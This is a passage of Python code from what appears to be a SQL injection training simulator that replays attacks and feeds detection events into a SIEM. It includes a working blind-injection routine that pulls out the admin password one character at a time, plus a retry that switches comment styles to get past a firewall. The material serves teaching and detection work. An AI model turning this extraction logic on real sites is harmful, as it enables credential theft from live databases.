            for k in ("price", "amount"):
                if k in r:
                    try:
                        r[k] = float(r[k] or 0)
                    except ValueError:
                        raise SqliError("That needs a number.")
            cols = EDITABLE[table]
            extra = ", 1" if table == "products" else ""
            c.execute(f"INSERT INTO {table} ({', '.join(cols)}{', published' if table == 'products' else ''}) VALUES ({', '.join('?' for _ in cols)}{extra})", [r[k] for k in cols])
        elif op == "del":
            if not c.execute(f"DELETE FROM {table} WHERE id = ?", (rid,)).rowcount:
                raise SqliError("No such row.")
        else:
            raise SqliError("Unknown change.")
        c.commit()
    return {"ok": True, "message": "Saved."}


# ------------------------------------------------------------------ the blind extraction, automated
def blind(on: list, limit: int = 800, who: str | None = None) -> dict:
    """What a script does with the receipt checker: ask yes/no questions until the admin's password is spelled out."""
    d = {x for x in on if x in KITS["blind"]["defences"]}
    steps, recovered = [], ""
    q = "R-1001' AND {c} {end}"

    def ask(cond: str) -> bool:
        for end in ("--", "/*"):  # a firewall that blocks one comment style gets the other
            r = attempt("blind", {"no": q.format(c=cond, end=end)}, sorted(d), who)
            if r["blocked_by"] != "waf":
                break
        steps.append({"payload": r["fields"]["no"], "answer": bool(r["found"]), "blocked": r["blocked_by"]})
        return bool(r["found"])

    if len(steps) < limit and ask("length((SELECT password FROM users WHERE username='admin'))>0"):
        n = 1
        while n < 40 and len(steps) < limit and not ask(f"length((SELECT password FROM users WHERE username='admin'))={n}"):
            n += 1
        for pos in range(1, n + 1):
            lo, hi = 32, 126
            while lo < hi and len(steps) < limit:
                mid = (lo + hi) // 2
                if ask(f"unicode(substr((SELECT password FROM users WHERE username='admin'),{pos},1))>{mid}"):
                    lo = mid + 1
                else:
                    hi = mid
            recovered += chr(lo)
    return {"recovered": recovered, "requests": len(steps), "steps": steps[:12], "truncated": max(0, len(steps) - 12), "cracked": _crack([[recovered]]) if re.fullmatch(r"[0-9a-f]{32}", recovered) else []}


# ------------------------------------------------------------------ the scripted attacker session, with and without defences
def plan(kit_id: str, on: list) -> dict:
    kit = KITS.get(kit_id)
    if not kit:
        raise SqliError("Unknown attack.")
    d = sorted({x for x in on if x in kit["defences"]})
    trace, funnel = [], dict(requests=0, blocked=0, errors=0, injected=0, leaked_rows=0, bypassed=0, changed=0)
    blind_res = None
    for label, first, alt in kit["steps"]:
        if first.get("no") == "BLIND" or first.get("username") == "BLIND":
            blind_res = blind(d)
            funnel["requests"] += blind_res["requests"]
            funnel["blocked"] += sum(1 for s in blind_res["steps"] if s["blocked"])
            ok = bool(blind_res["recovered"])
            funnel["leaked_rows"] += 1 if ok else 0
            trace.append({"label": label, "fields": {"no": f"({blind_res['requests']} yes/no questions)"}, "outcome": "leaked" if ok else "normal", "blocked_by": None, "status": 200,
                          "impact": (f"The admin's password value was spelled out: {blind_res['recovered']}" if ok else "Every answer was \"no\": nothing could be learned."), "sql": "", "segments": [], "rows": [],
                          "columns": [], "log": [f"web: {blind_res['requests']} near-identical requests to /fees/receipt from 203.0.113.66"], "error": None, "params": None, "cracked": blind_res["cracked"], "changes": [],
                          "leaked": {"rows": 1 if ok else 0, "tables": ["users"] if ok else [], "values": 1 if ok else 0}})
            continue
        r = attempt(kit_id, first, d)
        funnel["requests"] += 1
        evaded = False
        if r["blocked_by"] == "waf" and alt:
            funnel["blocked"] += 1
            r = attempt(kit_id, alt, d)
            funnel["requests"] += 1
            evaded = r["blocked_by"] is None
        if r["blocked_by"]:
            funnel["blocked"] += 1
        funnel["errors"] += 1 if r["outcome"] == "error" else 0
        funnel["injected"] += 1 if r["outcome"] in ("bypassed", "leaked", "injected", "tampered") else 0
        funnel["changed"] += 1 if r["outcome"] == "tampered" else 0
        funnel["leaked_rows"] += r["leaked"]["rows"]
        funnel["bypassed"] += 1 if r["outcome"] == "bypassed" else 0
        trace.append({"label": label + (" (rewritten to get past the firewall)" if evaded else ""), **{k: r[k] for k in ("fields", "outcome", "blocked_by", "status", "impact", "sql", "segments", "rows", "columns", "log", "error", "params", "cracked", "leaked", "changes")}})
    broke_in = funnel["bypassed"] > 0 or funnel["leaked_rows"] > 0 or funnel["changed"] > 0
    return {"kit": kit_id, "name": kit["name"], "defences": d, "funnel": funnel, "trace": trace, "succeeded": broke_in, "blind": blind_res, "_trace": trace}


def _script(p: dict) -> list:
    ip = siem._ext_ip()
    out = []
    t = 0.0
    for s in p["_trace"]:
        payload = " ".join(str(v) for k, v in s["fields"].items() if k != "password")[:90]
        blocked = bool(s["blocked_by"])
        out.append((t, s["label"], "Initial Access", "T1190", [("web", "http.sqli", 3, None, ip, f"{'blocked' if blocked else 'passed'} payload {payload}", {"blocked": blocked, "payload": payload})]))
        t += 1.5
        if s["outcome"] == "bypassed":
            out.append((t, "The page signs the attacker in", "Initial Access", "T1078", [("auth", "auth.sqli_login", 4, "admin", ip, f"sign-in as admin from {ip} with a SQL injection payload in the username", {"payload": payload})]))
            t += 1.5
        if s["outcome"] == "tampered":
            ch = s["changes"][:3]
            out.append((t, "Records are changed through the page", "Impact", "T1565.001", [("app", "db.injected_write", 4, None, ip, f"{len(s['changes'])} values in users changed through an injected UPDATE from {ip}: " + ", ".join(f"{x['user']}.{x['column']}" for x in ch),
                                                                                              {"changes": len(s["changes"]), "columns": sorted({x["column"] for x in ch}), "tables": ["users"]})]))
            t += 1.5
        if s["outcome"] == "leaked":
            rows, tables = max(1, s["leaked"]["rows"]), s["leaked"]["tables"] or ["users"]
            out.append((t, "The database returns data it should not", "Collection", "T1213", [("app", "db.injected_read", 4, None, ip, f"{rows} rows read from {', '.join(tables)} through an injected query from {ip}",
                                                                                               {"rows": rows, "tables": tables})]))
            t += 1.5
    if not out:
        out.append((0.0, "The attack is turned away", "Initial Access", "T1190", [("web", "http.sqli", 3, None, ip, "blocked payload", {"blocked": True})]))
    return out


def build(kit_id: str, on: list) -> dict:
    p = plan(kit_id, on)
    p["_script"] = _script(p)
    p["steps"] = [{"t": t, "stage": s, "tactic": tac, "technique": tech, "events": len(e)} for t, s, tac, tech, e in p["_script"]]
    p["events"] = sum(len(s[4]) for s in p["_script"])
    p["seconds"] = p["_script"][-1][0]
    return p


def public(p: dict) -> dict:
    return {k: v for k, v in p.items() if not k.startswith("_")}


RUNS: dict[str, dict] = {}


def run(p: dict, who: str = "") -> str:
    cid = uuid.uuid4().hex[:10]
    script = p["_script"]
    state = {"id": cid, "kit": p["kit"], "name": p["name"], "state": "running", "done": 0, "total": len(script), "current": "", "started": time.time(), "by": who}
    RUNS[cid] = state
    for old in sorted(RUNS, key=lambda k: RUNS[k]["started"])[:-20]:
        RUNS.pop(old, None)

    def go():
        t0 = time.time()
        try:
            for t, stage, _tac, _tech, events in script:
                wait = t - (time.time() - t0)
                if wait > 0:
                    time.sleep(wait)
                state["current"] = stage
                for src, kind, sev, actor, ip, msg, data in events:
                    siem.emit_on(None, src, kind, sev, actor, ip, msg, data)
                state["done"] += 1
            state["state"] = "finished"
        except Exception as e:  # keep the simulator alive
            state["state"] = f"stopped: {type(e).__name__}"
        state["current"] = ""

    threading.Thread(target=go, daemon=True, name=f"scn-sqli-{cid}").start()
    return cid


def lab_ip(who: str) -> str:
    h = int(hashlib.sha256(who.encode()).hexdigest()[:8], 16)
    return f"45.{h % 200 + 20}.{(h >> 8) % 250 + 1}.{(h >> 16) % 250 + 2}"


def feed(res: dict, who: str) -> None:
    """What one hands-on request looks like to the SIEM: the attack attempt, and the damage when it worked."""
    ip = lab_ip(who)
    payload = " ".join(str(v) for k, v in res["fields"].items() if k != "password")[:90]
    if not re.search(r"['\"]|--|/\*|\bunion\b|\bselect\b|\bor\b\s", payload, re.I):
        return  # an ordinary request is not an event worth an alert
    blocked = bool(res["blocked_by"])
    siem.emit_on(None, "web", "http.sqli", 3, None, ip, f"{'blocked' if blocked else 'passed'} payload {payload}", {"blocked": blocked, "payload": payload})
    if res["outcome"] == "bypassed":
        siem.emit_on(None, "auth", "auth.sqli_login", 4, "admin", ip, f"sign-in as {res['signed_in']['username']} from {ip} with a SQL injection payload in the username", {"payload": payload})
    elif res["outcome"] == "tampered":
        ch = res["changes"][:3]
        siem.emit_on(None, "app", "db.injected_write", 4, None, ip, f"{len(res['changes'])} values in users changed through an injected UPDATE from {ip}: " + ", ".join(f"{x['user']}.{x['column']}" for x in ch),
                     {"changes": len(res["changes"]), "columns": sorted({x["column"] for x in ch}), "tables": ["users"]})
    elif res["outcome"] == "leaked":
        siem.emit_on(None, "app", "db.injected_read", 4, None, ip, f"{res['leaked']['rows']} rows read from tables the page never uses, through an injected query from {ip}",
                     {"rows": res["leaked"]["rows"], "tables": res["leaked"]["tables"] or ["users"]})


def feed_blind(b: dict, who: str) -> None:
    """A burst of near-identical requests, then the result. One alert for the burst is the point: a hundred requests look like one attack, not a hundred."""
    ip = lab_ip(who)
    for st in b["steps"][:6]:
        siem.emit_on(None, "web", "http.sqli", 3, None, ip, f"{'blocked' if st['blocked'] else 'passed'} payload {st['payload'][:90]}", {"blocked": bool(st["blocked"]), "payload": st["payload"][:90]})
    if b["recovered"]:
        siem.emit_on(None, "app", "db.injected_read", 4, None, ip, f"1 value read from users through {b['requests']} injected yes/no queries from {ip}", {"rows": 1, "tables": ["users"]})
